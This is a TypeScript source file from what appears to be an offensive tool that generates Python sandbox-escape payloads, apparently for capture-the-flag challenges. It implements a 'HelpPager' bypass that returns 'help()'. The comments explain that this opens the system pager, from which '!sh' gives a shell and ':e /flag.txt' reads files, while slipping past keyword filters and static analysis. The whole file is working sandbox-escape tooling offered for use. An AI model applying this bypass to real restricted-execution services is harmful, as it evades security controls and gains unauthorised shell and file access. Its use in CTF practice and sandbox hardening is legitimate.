import type { LimitationState, PayloadResult } from '../../types';
import type { GeneratorOptions, PayloadGenerator } from '../types';

/**
 * Uses Python's built-in `help()` to open an interactive pager.
 *
 * `help()` without arguments opens the interactive help utility, which
 * internally uses `less` (or the system pager).  From the pager the
 * attacker can:
 *   - `!sh` — shell escape from less (if not disabled)
 *   - `:e /flag.txt` — open a file in vi-mode pager
 *   - Navigate modules and built-in documentation
 *
 * This bypasses static code analysis entirely since the payload is
 * just `help()` — no dangerous keywords appear in the source text.
 *
 * Note: requires `help` to be available.  `help` is usually registered
 * by the `site` module in interactive Python but may be absent in some
 * restricted-execution environments.
 */
function generate(_code: string, limitations: LimitationState, options?: GeneratorOptions): PayloadResult | null {
  // Requires builtins — won't work if __builtins__ is blocked
  if (limitations.keywordBlacklist?.includes('__builtins__')) {
    return null;
  }

  const ctx = options?.executionContext ?? 'exec';
  // help() is a function-call expression returning None —
  // valid in all execution contexts (exec, eval, bare).
  void ctx;

  const payload = 'help()';

  if (limitations.maxLength > 0 && payload.length > limitations.maxLength) return null;

  return { payload, technique: 'HelpPager', category: 'bypass' };
}

export const bypassHelpPager: PayloadGenerator = {
  name: 'bypassHelpPager',
  description:
    'Open interactive Python help pager (help()) — from less pager ' +
    'shell escape (!sh), file open (:e /flag.txt), or module browsing',
  category: 'bypass',
  generate,
};
